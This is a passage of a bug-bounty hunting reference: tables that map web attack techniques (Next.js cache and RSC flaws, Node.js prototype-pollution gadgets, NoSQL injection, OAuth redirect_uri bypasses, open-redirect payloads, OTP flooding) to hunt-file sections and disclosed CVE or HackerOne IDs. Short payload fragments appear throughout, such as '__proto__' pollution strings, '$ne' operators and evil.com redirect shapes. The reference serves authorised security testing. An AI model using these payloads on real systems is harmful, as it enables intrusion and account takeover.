| ISR revalidation race cached 204 | ISR revalidation race → cached HTTP 204 | hunt-nextjs.md → Disclosed Report Citations | CVE-2025-49826 |
| HTML→RSC response swap | GET page with RSC headers returns RSC payload instead of HTML | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2025-49005 |
| RSC cache-variant / cache-busting collision | Vary ?_rsc= collision poisons shared cache | hunt-nextjs.md → Bypass Techniques | CVE-2026-44576, CVE-2026-44582 |
| fetch-body cross-user cache leak | same server-side fetch URL, different body cached | hunt-nextjs.md → Disclosed Report Citations | CVE-2026-64647, CVE-2026-64648 |
| RSC data-route leakage | /_next/data/ or ?_rsc= returns pageProps middleware fails to protect | hunt-nextjs.md → Crown Jewel Targets | CVE-2026-44572, CVE-2026-44575 |
| Source map exposure | productionBrowserSourceMaps or .map under /_next/static returns sourcesContent | hunt-nextjs.md → Step-by-Step Hunting Methodology | - |
| Dev WebSocket CSWSH / source leak | dev HMR WebSocket Origin gap | hunt-nextjs.md → Disclosed Report Citations | CVE-2025-48068, CVE-2026-27977 |
| Request smuggling via rewritten routes | Transfer-Encoding chunked on DELETE/OPTIONS to proxied routes | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2026-29057 |
| Response queue poisoning | one crafted request parsed as two | hunt-nextjs.md → Bypass Techniques | CVE-2024-34350 |
| rewrites/redirects hostname SSRF | hostname interpolation in rewrites()/redirects() | hunt-nextjs.md → Disclosed Report Citations | CVE-2026-64645 |
| _next path traversal | --path-as-is /_next/%2e%2e/ | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2018-6184 |
| _error page XSS | custom 404/500 _error pages (≤7.0.1) | hunt-nextjs.md → Attack Surface Signals | CVE-2018-18282 |
| Sentry @sentry/nextjs tunnel SSRF | unsanitized tunnel input → fetch arbitrary URLs, reflect responses | hunt-nextjs.md → Real Impact Examples | CVE-2023-46729, GHSA-2rmr-xw8m-22q9 |
| WebSocket upgrade SSRF | self-hosted Node crafted WebSocket upgrade | hunt-nextjs.md → Disclosed Report Citations | CVE-2026-44578 |
| i18n DoS | i18n subsystem DoS | hunt-nextjs.md → Disclosed Report Citations | CVE-2022-21721 |

---

## Node.js / Express

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Server-side PP → RCE via EJS outputFunctionName | deep-merge JSON body pollutes Object.prototype; EJS reads inherited outputFunctionName | hunt-nodejs.md → Payload & Detection Patterns | CVE-2022-29078, H1 #1217956 |
| PP → child_process options gadget | pollute shell/argv0/NODE_OPTIONS/execArgv; spawn/fork reads inherited options | hunt-nodejs.md → Payload & Detection Patterns | H1 #878181 |
| Handlebars AST PP gadget | pollute type/body MustacheStatement AST; constructor path RCE | hunt-nodejs.md → Step-by-Step Hunting Methodology | H1 #1043752 |
| Pug block PP gadget | pollute block Text val breaking out of template | hunt-nodejs.md → Step-by-Step Hunting Methodology | - |
| lodash.template SSTI via PP | pollute variable/sourceURL options into _.template | hunt-nodejs.md → Payload & Detection Patterns | CVE-2021-23337, H1 #904672 |
| TypeORM PP → SQLi | pollute where clause merged into subsequent find() | hunt-nodejs.md → Step-by-Step Hunting Methodology | CVE-2020-8158, H1 #869574 |
| json spaces / status oracle | POST __proto__ json spaces/status; pretty-print or 555 confirms PP non-destructively | hunt-nodejs.md → Step-by-Step Hunting Methodology | - |
| qs PP DoS | a[__proto__]&a[length]=100000000 deep object build | hunt-nodejs.md → Payload & Detection Patterns | CVE-2022-24999 |
| node-serialize RCE | unserialize() with _$$ND_FUNC$$_ function | hunt-nodejs.md → Step-by-Step Hunting Methodology | CVE-2017-5941 |
| console.table PP | prototype pollution via console.table | hunt-nodejs.md → Disclosed Report Citations | CVE-2022-21824, H1 #1431042 |
| trust proxy XFF spoofing | app.set('trust proxy') + req.ip ACLs/rate-limits | hunt-nodejs.md → Step-by-Step Hunting Methodology | H1 #382678 |
| lodash merge/defaultsDeep PP | unsafe recursive merge copies __proto__/constructor.prototype | hunt-nodejs.md → Common Root Causes | CVE-2018-16487, CVE-2019-10744, CVE-2020-8203 |
| jQuery $.extend deep PP | $.extend(true, ...) copies __proto__ | hunt-nodejs.md → Disclosed Report Citations | CVE-2019-11358, H1 #454365 |
| defaults-deep / merge.recursive PP | ecosystem merge utilities without hasOwnProperty guards | hunt-nodejs.md → Disclosed Report Citations | H1 #380878, H1 #381194 |
| cached-path-relative PP | package PP | hunt-nodejs.md → Disclosed Report Citations | CVE-2018-16472, H1 #390847 |
| client-side PP → DOM XSS | ?__proto__[polluted]= parsed by jQuery BBQ / can-deparam → DOM sink | hunt-nodejs.md → Crown Jewel Targets | H1 #986386 |
| Kibana PP → RCE | Upgrade Assistant / TSVB merge → RCE | hunt-nodejs.md → Real Impact Examples | CVE-2020-7012, CVE-2020-7013, H1 #852613, H1 #861744 |
| Kibana other RCEs | Kibana console/reporting/auth RCE family | hunt-nodejs.md → Disclosed Report Citations | CVE-2019-7609, CVE-2024-37287, CVE-2025-25014, CVE-2024-12556 |
| Rocket.Chat admin PP → RCE | server-side PP under admin path | hunt-nodejs.md → Real Impact Examples | CVE-2023-23917, H1 #1631258 |
| pm2.install command injection | ecosystem exec() with string args | hunt-nodejs.md → Disclosed Report Citations | H1 #633364, H1 #630227 |
| node-df insecure concat RCE | command concatenation | hunt-nodejs.md → Disclosed Report Citations | H1 #703412 |
| static/send path traversal | send/serve-static/express.static normalization bugs | hunt-nodejs.md → Step-by-Step Hunting Methodology | - |
| child-process environment injection | PP into process env options | hunt-nodejs.md → Disclosed Report Citations | H1 #878181 |
| piscina PP | piscina package PP | hunt-nodejs.md → Disclosed Report Citations | CVE-2026-55388 |

---

## NoSQL Injection

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Login operator injection | JSON/form login; password/username accepts object | hunt-nosqli.md → Step-by-Step Hunting Methodology | - |
| URL/form bracket injection | Express qs parses username[$ne]= / password[$gt]= on GET and form | hunt-nosqli.md → Payload & Detection Patterns | - |
| $where JS injection | search/filter params reach $where/mapReduce/$function strings | hunt-nosqli.md → Step-by-Step Hunting Methodology | - |
| $where error-based dump | Rocket.Chat throw this.field → value appears in API error body | hunt-nosqli.md → Step-by-Step Hunting Methodology | H1 #1130874 |
| Blind $regex oracle | token/email fields; char-by-char reset-token leak → ATO | hunt-nosqli.md → Step-by-Step Hunting Methodology | CVE-2018-3783, H1 #386807 |
| getPasswordPolicy pre-auth token leak | unauthenticated check-token RPC; params.token into findOne | hunt-nosqli.md → Disclosed Report Citations | CVE-2021-22911, H1 #1130721 |
| users.list blocklist bypass | admin list API strips fields but not top-level $where | hunt-nosqli.md → Common Root Causes | H1 #1130874 |
| Mongoose populate match sift RCE | populate({match}) → sift() compiles $where to raw JS on Node | hunt-nosqli.md → Crown Jewel Targets | CVE-2024-53900, CVE-2025-23061 |
| $or nest bypass of $where check | single-level $where check misses inside $or | hunt-nosqli.md → Bypass Techniques | CVE-2025-23061 |
| typeof global sift RCE guard | predicate returns true on Mongo, executes in Node sift | hunt-nosqli.md → Payload & Detection Patterns | CVE-2024-53900 |
| YourSpotify token[$ne] middleware bypass | ?token[$ne]=DOESNOTEXIST public-token auth | hunt-nosqli.md → Step-by-Step Hunting Methodology | CVE-2024-28192 |
| Prisma resetToken type confusion | resetToken as string erased at runtime; JSON/extended/urlencoded/j: cookie injects not/contains | hunt-nosqli.md → Payload & Detection Patterns | - |
| getS3FileUrl NoSQLi | NoSQLi on file-serving method leaks signed S3 URLs | hunt-nosqli.md → Disclosed Report Citations | CVE-2022-35246, H1 #1458020 |
| listEmojiCustom unauth timing | Meteor method delay oracle | hunt-nosqli.md → Disclosed Report Citations | CVE-2023-28359, H1 #1757676 |
| CouchDB design-doc header leak | _design/ _show/_list/_update expose Authorization/Cookie | hunt-nosqli.md → Step-by-Step Hunting Methodology | CVE-2023-45725 |
| Redis CRLF command injection | input into inline command mode; gopher SSRF to CONFIG/FLUSHALL | hunt-nosqli.md → Step-by-Step Hunting Methodology | CVE-2026-42586 |

---

## NTLM Info Disclosure

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Anonymous NTLM Type-2 AV_PAIRS capture | WWW-Authenticate: NTLM/Negotiate offered anonymously | hunt-ntlm-info.md → Step-by-Step Hunting Methodology | H1 #853284 |
| HTML injection → netNTLM hash | reflected HTML sink on Windows env triggers cross-origin NTLM | hunt-ntlm-info.md → Real Impact Examples | H1 #1054382 |
| SharePoint FrontPage metadata disclosure | /_vti_inf.html on exposed SharePoint | hunt-ntlm-info.md → Disclosed Report Citations | H1 #761617 |
| Exposed SharePoint web services | anonymous Type-2 on /_vti_bin/ | hunt-ntlm-info.md → Common Root Causes | H1 #300539 |
| Exchange SSRF → internal SMB/NTLM | SSRF reaches internal SMB/NTLM services | hunt-ntlm-info.md → Disclosed Report Citations | H1 #341876 |
| SMB file:// URL NTLM auth trigger | client NTLM auth to attacker servers | hunt-ntlm-info.md → Disclosed Report Citations | H1 #726117 |
| Dual-auth IIS public-zone binding | Forms+NTLM on public IIS; Extended Protection None | hunt-ntlm-info.md → Common Root Causes | - |
| WIN-XXXXXXXXXXX hostname leak | default Windows-installer hostname in AV_PAIRS | hunt-ntlm-info.md → Step-by-Step Hunting Methodology | - |

---

## OAuth / OIDC

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| redirect_uri startsWith prefix bypass | validator uses startsWith not exact match | hunt-oauth.md → Disclosed Report Citations | H1 #405100, H1 #2559, H1 #2575 |
| redirect_uri path traversal | callback path traversal normalizes to attacker | hunt-oauth.md → Step-by-Step Hunting Methodology | H1 #1861974 |
| redirect_uri host suffix (legit.evil.com) | subdomain extension of whitelist | hunt-oauth.md → Disclosed Report Citations | H1 #2559, H1 #405100 |
| redirect_uri userinfo @ confusion | https://legit.com@evil.com; WHATWG @ before first / | hunt-oauth.md → Browser-parse vs server-parse — redirect_uri prefix-match bypass shapes | - |
| IDN homograph redirect_uri | ASCII-only string check; punycode confusable domain | hunt-oauth.md → Bypass Techniques | H1 #861940 |
| pseudo-protocol redirect_uri XSS | validator checks :// presence only; javascript:/data: pass | hunt-oauth.md → Payload & Detection Patterns | H1 #131052 |
| double-encoded hash %2523 token into location.hash | whitelisted open redirect + %2523→# | hunt-oauth.md → Payload & Detection Patterns | H1 #131202 |
| IPv6 double-@ dual-parser loopback bypass | native-app redirect_uri=http://localhost; backend first @, Chrome last @ | hunt-oauth.md → Step-by-Step Hunting Methodology | Google coordinated |
| open redirect chain via whitelisted domain | redirect_uri = open redirect on legit domain | hunt-oauth.md → Bypass Techniques | - |
| OAuth 1.0a login CSRF token replay | no state; oauth_token/oauth_verifier not session-bound | hunt-oauth.md → Disclosed Report Citations | H1 #2228, H1 #13555, H1 #46485 |
| OAuth 1.0a callback path-only traversal | callback-locking assumes complete URI; relative path passes | hunt-oauth.md → Disclosed Report Citations | H1 #110293 |
| requestTokenAndRedirect composite leak | host whitelist but appends token+verifier to bounce | hunt-oauth.md → Disclosed Report Citations | H1 #7900, H1 #9460 |
| oauth_callback reflected XSS | OAuth 1.0a callback reflected unsanitized | hunt-oauth.md → Disclosed Report Citations | H1 #87040 |
| OAuth 1.0a signature timing oracle | non-constant-time ==/=== signature comparison | hunt-oauth.md → Disclosed Report Citations | H1 #31168 |
| state CSRF missing/unbound | state absent, predictable, or client-side only | hunt-oauth.md → Common Root Causes | H1 #2688, H1 #111218, H1 #118737 |
| Referer token leak on callback landing | tokens in URL; outbound analytics/language requests leak | hunt-oauth.md → Real Impact Examples | H1 #292783, H1 #166942, H1 #140432 |
| referrerpolicy unsafe-url full Referer leak | limited-HTMLi landing + Link preload header or injected attribute | hunt-oauth.md → Bypass Techniques | - |
| CSS-exfil OAuth token (no XSS) | DOMPurify passes style; ad-script appends query; import chain | hunt-oauth.md → Payload & Detection Patterns | Voorivex |
| IdP email trust homoglyph 0-click | app keys by email claim; casting collation; GitLab IdP delivers | hunt-oauth.md → Step-by-Step Hunting Methodology | Voorivex |
| consent-step CSRF | POST /oauthAuthorize no Origin/CSRF | hunt-oauth.md → Disclosed Report Citations | H1 #215381 |
| consent double-clickjacking | new-tab overlay; bypasses XFO | hunt-oauth.md → Real Impact Examples | H1 #3287060 |
| consent scope misrepresentation | UI declares less than issued | hunt-oauth.md → Disclosed Report Citations | H1 #434763 |
| token-exchange race revocation bypass | N concurrent exchanges of same code; revoke kills one | hunt-oauth.md → Disclosed Report Citations | H1 #55140 |
| token-exchange Host header SSRF | token URL rebuilt from Host | hunt-oauth.md → Disclosed Report Citations | H1 #398799 |
| signed-dashboard arbitrary subdomain | install_app store param into signed Location | hunt-oauth.md → Disclosed Report Citations | H1 #405697 |
| error-path open redirect | invalid scope still 302s to redirect_uri | hunt-oauth.md → Bypass Techniques | H1 #55525 |
| OAuth error page reflected XSS | /oauth2/fallbacks/error params reflected | hunt-oauth.md → Disclosed Report Citations | H1 #456333, H1 #1216203 |
| pre-registration unverified email ATO | victim email pre-registered; OAuth login claims account | hunt-oauth.md → Disclosed Report Citations | H1 #1074047, H1 #1212374 |
| email-verify GET vs POST bypass | interstitial on GET only; POST issues code | hunt-oauth.md → Common Root Causes | H1 #922456 |
| email not reserved re-registration ATO | IdP email not canonical; re-register splits identity | hunt-oauth.md → Disclosed Report Citations | H1 #1815463 |
| email-confirmation misrouting SSO ATO | confirmation link for new email to old address | hunt-oauth.md → Disclosed Report Citations | H1 #791775, H1 #796956 |
| invitation auto-confirms email SSO | invite accept verifies invitee email | hunt-oauth.md → Disclosed Report Citations | H1 #2037902 |
| no email verification → Zendesk SSO | signup unverified; claim support+1 | hunt-oauth.md → Disclosed Report Citations | H1 #734936 |
| Flash crossdomain.xml token read | allow-access-from=* on OAuth dir; SWF gadget | hunt-oauth.md → Disclosed Report Citations | H1 #136582, H1 #176308 |
| missing SSL pinning MITM token | no cert validation on OAuth client | hunt-oauth.md → Disclosed Report Citations | H1 #168538 |
| OAuth token in logcat | SDK logs token; any app reads logcat | hunt-oauth.md → Disclosed Report Citations | H1 #44492, H1 #5314 |
| embedded client_secret APK | secret in APK resources | hunt-oauth.md → Attack Surface Signals | H1 #5314 |
| mobile deep link arbitrary URL | push_notification_webview accepts any URL | hunt-oauth.md → Step-by-Step Hunting Methodology | - |
| localhost whitelist live client ATO | http://localhost on production client_id; mobile binds localhost | hunt-oauth.md → Common Root Causes | OtterSec/Web3Auth |
| GSI auto_select zero-interaction | auto_select:true + prompt(); no consent screen | hunt-oauth.md → Flow Identification | - |
| GSI vs legacy dual whitelist | Authorized origins vs redirect URIs independent | hunt-oauth.md → Flow Identification | - |
| vanity custom-domain redirect sink | phame blog mirrored under attacker domain | hunt-oauth.md → Bypass Techniques | H1 #3596 |
| nested authorize-as-open-redirect | app authorize endpoint as redirect_uri of another IdP | hunt-oauth.md → Bypass Techniques | H1 #3930 |
| Greenhouse debug exception leak | oauth_redirect_uri in cookie; malformed state triggers show_exceptions | hunt-oauth.md → Disclosed Report Citations | H1 #315205 |
| PKCE downgrade | remove code_challenge; token still issued | hunt-oauth.md → OIDC-Specific Attacks | - |
| dynamic client registration abuse | unauthenticated registration_endpoint | hunt-oauth.md → OIDC-Specific Attacks | - |
| SAMLResponse replay | no AssertionID single-use | hunt-oauth.md → OIDC-Specific Attacks | H1 #888930 |
| openssl_verify -1 coerced success | logout path bool-cast of verify error | hunt-oauth.md → OIDC-Specific Attacks | H1 #213789 |
| XML Signature Wrapping | verified signature ≠ consumed Response | hunt-oauth.md → OIDC-Specific Attacks | H1 #812064 |
| entityId trailing-space cross-org | spaced entityId prioritized after auth | hunt-oauth.md → OIDC-Specific Attacks | H1 #976603 |
| unauth addSamlProvider cert clear | client-reachable config-mutator | hunt-oauth.md → OIDC-Specific Attacks | H1 #1049375 |
| SSO ticket theft hash-fragment 307 | referrer %23 fragment; 307 to SVG XSS | hunt-oauth.md → OIDC-Specific Attacks | H1 #265943 |
| client-side SSO JWT hardcoded secret | REACT_APP secret in source map | hunt-oauth.md → OIDC-Specific Attacks | H1 #638635 |
| SSO bootstrap plaintext HTTP | IdP redirect over http:// | hunt-oauth.md → OIDC-Specific Attacks | H1 #703759 |
| SAML signup %0d%0a domain bypass | trailing control chars pass enforcement | hunt-oauth.md → OIDC-Specific Attacks | H1 #2101076 |
| SSO feature toggle hides button not route | /apps/user_oidc/id4me still reachable | hunt-oauth.md → OIDC-Specific Attacks | H1 #2376929 |
| SAML email-param open redirect + login CSRF | GET sign_in?email auto-starts SSO | hunt-oauth.md → OIDC-Specific Attacks | H1 #171398, H1 #178345 |
| SSO gateway username indexing | no robots.txt; Google indexes /people/ | hunt-oauth.md → OIDC-Specific Attacks | H1 #161659, H1 #298990 |
| SAMLResponse XXE | DOCTYPE entity in SAMLResponse | hunt-oauth.md → Disclosed Report Citations | H1 #106865 |
| bearer reuse pooled connection | libcurl keep-alive reuses previous bearer | hunt-oauth.md → Disclosed Report Citations | CVE-2022-22576, H1 #3595753 |
| prompt=none silent reauth | skip re-authentication | hunt-oauth.md → OIDC-Specific Attacks | - |
| email claim +tag injection | split on +; claim matches victim | hunt-oauth.md → OIDC-Specific Attacks | - |
| social login CSRF pre-bind | link victim IdP to attacker account; silent login | hunt-oauth.md → OIDC-Specific Attacks | - |

---

## Open Redirect

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Protocol-relative //evil.com | redirect param accepts protocol-relative | hunt-open-redirect.md → Payload & Detection Patterns | H1 #223326 |
| N-slash padding /// //// | // blocked; each prefix hits different normalizer | hunt-open-redirect.md → Bypass Techniques | H1 #537047, H1 #794144, H1 #76738 |
| bare-scheme https:evil.com | parser requires // | hunt-open-redirect.md → Payload & Detection Patterns | H1 #260744, H1 #411723 |
| single-slash http:/www.evil.com | scheme with one slash | hunt-open-redirect.md → Payload & Detection Patterns | H1 #6357 |
| backslash as second slash | browsers accept \ as / | hunt-open-redirect.md → Bypass Techniques | H1 #1782514, H1 #3581815, H1 #2812583 |
| at-sign userinfo confusion | https://target.com@evil.com | hunt-open-redirect.md → Payload & Detection Patterns | H1 #330008, H1 #842035 |
| bare @evil.com/ prefix | no scheme; missing trailing slash flips host | hunt-open-redirect.md → Bypass Techniques | H1 #155222, H1 #39631, H1 #309058 |
| @ + path traversal | evil.com@target.com/../ | hunt-open-redirect.md → Payload & Detection Patterns | H1 #625546, H1 #840736 |
| ..; semicolon segment | //evil.com/..;/css | hunt-open-redirect.md → Payload & Detection Patterns | H1 #1530396, H1 #387007 |
| ..// traversal | /..//evil.com | hunt-open-redirect.md → Payload & Detection Patterns | H1 #169759, H1 #3599248 |
| encoded traversal %2e%2e | Firefox-only; server/browser differential | hunt-open-redirect.md → Payload & Detection Patterns | H1 #1354255, H1 #45516, H1 #99435 |
| TLD appendage leading dot | app concatenates suffix; .np/.mx registerable | hunt-open-redirect.md → Payload & Detection Patterns | H1 #103772, H1 #55546 |
| expired registrable whitelist domain | whitelisted domain re-registrable | hunt-open-redirect.md → Real Impact Examples | H1 #1327742 |
| substring stristr contains-check | evil.com?target.com or target.com.evil.com passes | hunt-open-redirect.md → Common Root Causes | H1 #44157, H1 #236599, H1 #798742 |
| prefix startsWith marker reflection | https://target.com.evil.com passes startsWith | hunt-open-redirect.md → Common Root Causes | H1 #330008 |
| whitelist-position query/fragment decoy | //evil.com/?target.com or #.target.com | hunt-open-redirect.md → Bypass Techniques | H1 #1213580, H1 #798742 |
| OAuth error-path unvalidated bounce | invalid_scope/access_denied bounces to redirect_uri | hunt-open-redirect.md → Common Root Causes | H1 #26962, H1 #55525, H1 #972601, H1 #1245165 |
| OAuth state leak ATO | state redirects with callback incl. token material | hunt-open-redirect.md → Real Impact Examples | H1 #1245165, H1 #846389 |
| post_logout_redirect_uri | OIDC post-logout URI attacker-controlled | hunt-open-redirect.md → Disclosed Report Citations | H1 #1369806 |
| Host header shortener hijack | shortener built from Host/X-Forwarded-Host | hunt-open-redirect.md → Real Impact Examples | H1 #210875, H1 #1479889, H1 #7357 |
| SAML // path-doubling interstitial | sign_in//evil.com past leave-site warning | hunt-open-redirect.md → Disclosed Report Citations | H1 #178345, H1 #171398 |
| SAML extra-dots domain config | hackerone..com passes loose domain match | hunt-open-redirect.md → Common Root Causes | H1 #171398 |
| double-encoded fullwidth dot | %25E3%2580%2582 + trailing %3F | hunt-open-redirect.md → Payload & Detection Patterns | H1 #1032610 |
| control char %01 after scheme | keeps scheme kills strict match | hunt-open-redirect.md → Bypass Techniques | H1 #260744 |
| tag-strip <> prefix | HTML-stripping eats <> re-emits raw URL | hunt-open-redirect.md → Payload & Detection Patterns | H1 #196846 |
| base64 encoded target | url= + base64 | hunt-open-redirect.md → Payload & Detection Patterns | H1 #22142, H1 #373916, H1 #373932 |
| integer IP | http://2130706433/ | hunt-open-redirect.md → Payload & Detection Patterns | H1 #50752 |
| javascript: scheme redirect | return_url javascript: scheme | hunt-open-redirect.md → Payload & Detection Patterns | H1 #50379, H1 #683298 |
| form-action recipient sink | recipient controls where login POST goes | hunt-open-redirect.md → Real Impact Examples | H1 #49759, H1 #50752 |
| Location-header-only filter | header sanitized; in-page href still open | hunt-open-redirect.md → Common Root Causes | H1 #260744, H1 #140447 |
| encrypted redirect param forge | CBC cut-and-paste; encryption oracle same key | hunt-open-redirect.md → Common Root Causes | H1 #126203 |
| Rails redirect_to host override | params.merge honors attacker host key | hunt-open-redirect.md → Common Root Causes | H1 #214034, H1 #1865991 |
| Rails actions debug route | /rails/actions redirect sink | hunt-open-redirect.md → Common Root Causes | H1 #904059, H1 #3286945 |
| inconsistent wrapper coverage | jump.php/out.php wraps some content types not others | hunt-open-redirect.md → Common Root Causes | H1 #541862 |
| account disconnect next param | ?next= on disconnect/unlink | hunt-open-redirect.md → Attack Surface Signals | H1 #224317, H1 #238117 |
| stored multipart *_url redirect | resume_url stored then redirected by another user | hunt-open-redirect.md → Attack Surface Signals | H1 #203726 |
| Firebase Dynamic Links misconfig | regex lets ?link= redirect anywhere | hunt-open-redirect.md → Attack Surface Signals | H1 #1066410 |
| client-side window.location sink | reflected/JSONP into window.location | hunt-open-redirect.md → Common Root Causes | H1 #143240, H1 #1977222 |
| SVG upload onload redirect | SVG onload fires on trusted host | hunt-open-redirect.md → Bypass Techniques | H1 #104087, H1 #368927 |
| meta-refresh %00 tag split | meta-refresh with null byte | hunt-open-redirect.md → Bypass Techniques | H1 #978680 |
| Android exported activity deeplink | intent:// S.URL= exported activity | hunt-open-redirect.md → Attack Surface Signals | H1 #2555949, H1 #499348 |
| Flash SWF clickTag | clickTag/link redirect | hunt-open-redirect.md → Attack Surface Signals | H1 #6564, H1 #209520 |
| Brave linkshim shortcut skip | browser skips known redirector | hunt-open-redirect.md → Bypass Techniques | H1 #1579374, H1 #296706 |
| QR scanner auto-open | QR payload → redirect | hunt-open-redirect.md → Attack Surface Signals | H1 #1946534 |
| theme-preview domain_name | preview builder reflects host | hunt-open-redirect.md → Attack Surface Signals | H1 #101962 |
| CDN asset wrapper | get-cdn-asset?asset= reflects as host | hunt-open-redirect.md → Attack Surface Signals | H1 #905737 |
| PDF viewer file param | files_pdfviewer?file= accepts URL | hunt-open-redirect.md → Attack Surface Signals | H1 #131082 |
| noredirect toggle | flag flips sanitization | hunt-open-redirect.md → Disclosed Report Citations | H1 #246897 |
| path-based URL in path | full URL in path → Location | hunt-open-redirect.md → Disclosed Report Citations | H1 #469803 |
| index.php path concat | index.php.evil.com host concat | hunt-open-redirect.md → Payload & Detection Patterns | H1 #320376, H1 #439075, H1 #562417 |
| continue[to] sign-in flow | GitLab continue param | hunt-open-redirect.md → Disclosed Report Citations | H1 #215970 |
| transfer confirmation ATO | victim confirms transfer on attacker page | hunt-open-redirect.md → Real Impact Examples | H1 #905607, H1 #3723458 |
| CORS JSONP redirect_uri | redirect_uri chained to XSS via JSONP | hunt-open-redirect.md → Disclosed Report Citations | H1 #143240 |
| BigIP backslash quote-strip | \ quote-strip | hunt-open-redirect.md → Disclosed Report Citations | H1 #123625 |
| login return origin param | social-login origin param | hunt-open-redirect.md → Disclosed Report Citations | H1 #12949 |
| retURL signup POST | retURL in signup POST | hunt-open-redirect.md → Disclosed Report Citations | H1 #2414 |
| wp_http_referer | framework return-to | hunt-open-redirect.md → Disclosed Report Citations | H1 #277502 |
| logout returnTo | logout=URL | hunt-open-redirect.md → Disclosed Report Citations | H1 #1788006 |
| language-switch path poison | language switcher path | hunt-open-redirect.md → Disclosed Report Citations | H1 #52035 |
| reauth redirect_to | wordpress reauth | hunt-open-redirect.md → Disclosed Report Citations | H1 #129091 |
| CSP frame-src wildcard | frame-src * frames attacker | hunt-open-redirect.md → Disclosed Report Citations | H1 #1166766 |
| partner store selector POST | install_app[Select a store] | hunt-open-redirect.md → Disclosed Report Citations | H1 #405697 |

---

## OTP Flooding

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| OTP send no rate limit | unauthenticated send endpoint; monotonic 200/202 | hunt-otp-flooding.md → Common Root Causes | H1 #1780399, H1 #1060518 |
| client-side-only cooldown | JS timer; raw replay bypasses | hunt-otp-flooding.md → Bypass Techniques | - |
| header-keyed rate limit | X-Forwarded-For family rotates; decorative per-IP | hunt-otp-flooding.md → Bypass Techniques | H1 #1225164 |
| multi-endpoint counter split | each route has independent counter | hunt-otp-flooding.md → Bypass Techniques | - |
| concurrency race last_sent | non-atomic check-then-set | hunt-otp-flooding.md → Common Root Causes | - |
| identifier aliasing normalization | + prefix, leading zeros, whitespace → distinct buckets | hunt-otp-flooding.md → Bypass Techniques | - |
| phone truncation many-to-one | 11/12-digit truncated to 10; one victim many inputs | hunt-otp-flooding.md → Real Impact Examples | H1 #177551 |
| timer-reset state change | edit account clears cooldown | hunt-otp-flooding.md → Bypass Techniques | H1 #263010 |
| OTP verify brute force | no rate limit on verify; 6-digit space | hunt-otp-flooding.md → Crown Jewel Targets | H1 #1060541, H1 #903363 |
| TOTP verify brute force | authenticator 2FA unlimited guesses | hunt-otp-flooding.md → Crown Jewel Targets | H1 #1265709, CVE-2023-43320, CVE-2024-45404 |
| incomplete-fix lockout branch | lockout only in generation not validation | hunt-otp-flooding.md → Common Root Causes | CVE-2026-8760, CVE-2024-11178 |
| lockout transaction rollback | failure path rolls back lock write | hunt-otp-flooding.md → Common Root Causes | CVE-2026-35597 |
| no-expiry OTP | OTP never expires | hunt-otp-flooding.md → Common Root Causes | CVE-2026-8760 |
| recovery binding before OTP proof | recovery number stored without code proof | hunt-otp-flooding.md → Common Root Causes | - |
| send-side enumeration oracle | differential responses reveal account exists | hunt-otp-flooding.md → Real Impact Examples | H1 #1225164 |
| forgot-password mail bomb | unlimited reset emails | hunt-otp-flooding.md → Crown Jewel Targets | H1 #794395, H1 #126364 |
| confirmation email flood | resend_confirmation unlimited | hunt-otp-flooding.md → Crown Jewel Targets | H1 #774050, H1 #963368 |
| invitation email flood | invite-user feature | hunt-otp-flooding.md → Disclosed Report Citations | H1 #963368 |
| account-deletion mail flood | remove-account mass mailings | hunt-otp-flooding.md → Disclosed Report Citations | H1 #1723445 |
| voice call verification flood | automated call OTP | hunt-otp-flooding.md → Crown Jewel Targets | - |
| SMS OTP bombing CVE | missing rate limit on OTP-request API | hunt-otp-flooding.md → Disclosed Report Citations | CVE-2025-29998 |
| WordPress OTP weak brute force | 6-digit no attempt/time limit | hunt-otp-flooding.md → Disclosed Report Citations | CVE-2024-11178, CVE-2025-10658 |
| OneUptime resend ownership gap | resend-verification-code no ownership check | hunt-otp-flooding.md → Disclosed Report Citations | CVE-2026-30959 |
| route alias rate-limit key | /otp/send/.// mapped same handler distinct key | hunt-otp-flooding.md → Bypass Techniques | - |

---

## Prototype Pollution

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Client-side query/hash PP | ?__proto__[polluted]= parsed by BBQ/can-deparam | hunt-prototype-pollution.md → Step-by-Step Hunting Methodology | H1 #986386 |
| Wistia innerHTML gadget | pollute innerHTML; Wistia E-v1.js DOM sink | hunt-prototype-pollution.md → Real Impact Examples | H1 #986386 |
| jQuery transport_url/script.src gadget | pollute transport_url; script.src sink | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| jQuery url+dataType=script gadget | jQuery ≥3.0 $.get/$.getScript | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Google Analytics hitCallback | setTimeout(c,10) | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| GTM sequence eval | value needs trailing - | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Adobe DTM cspNonce innerHTML | innerHTML sink | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Reddit embed onload | iframe onload | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Vue+Mermaid template compile | %%{init} JSON.parse+merge; Vue template | hunt-prototype-pollution.md → Real Impact Examples | H1 #1106238 |
| fetch body/method gadget | fetch() inherits body/method | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| DOMPurify ALLOWED_ATTR bypass | PP bypasses sanitizer ≤2.0.12 | hunt-prototype-pollution.md → Real Impact Examples | - |
| js-xss/sanitize-html whitelist bypass | PP allowProtocols/whiteList | hunt-prototype-pollution.md → Payload & Detection Patterns | - |
| Kibana Timelion PP→RCE | .es().props label.__proto__.env; NODE_OPTIONS | hunt-prototype-pollution.md → Real Impact Examples | CVE-2019-7609 |
| Kibana SIEM signal regression | influencer_field_name.__proto__.sourceURL | hunt-prototype-pollution.md → Disclosed Report Citations | H1 #861744, H1 #852613 |
| lodash.template sourceURL RCE | pollute sourceURL → Function() | hunt-prototype-pollution.md → Payload & Detection Patterns | CVE-2021-23337, CVE-2026-4800 |
| lodash zipObjectDeep PP | path __proto__.z walks to Object.prototype | hunt-prototype-pollution.md → Disclosed Report Citations | CVE-2020-8203, H1 #712065 |
